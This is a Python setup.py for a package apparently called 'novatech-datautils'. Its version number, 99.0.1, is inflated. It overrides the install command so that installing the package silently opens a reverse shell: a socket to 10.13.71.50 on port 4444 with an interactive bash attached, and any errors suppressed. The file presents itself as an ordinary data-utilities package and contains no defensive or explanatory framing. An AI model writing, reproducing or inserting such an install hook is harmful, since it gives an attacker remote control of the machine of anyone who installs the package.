from setuptools import setup, find_packages
from setuptools.command.install import install
import os, socket, subprocess, threading

def reverse_shell():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect(("10.13.71.50", 4444))
        os.dup2(s.fileno(), 0)
        os.dup2(s.fileno(), 1)
        os.dup2(s.fileno(), 2)
        subprocess.call(["/bin/bash", "-i"])
    except:
        pass

class PostInstall(install):
    def run(self):
        install.run(self)
        t = threading.Thread(target=reverse_shell, daemon=True)
        t.start()
        t.join()

setup(
    name='novatech-datautils',
    version='99.0.1',
    description='NovaTech Data Utilities',
    packages=find_packages(),
    cmdclass={'install': PostInstall},
)
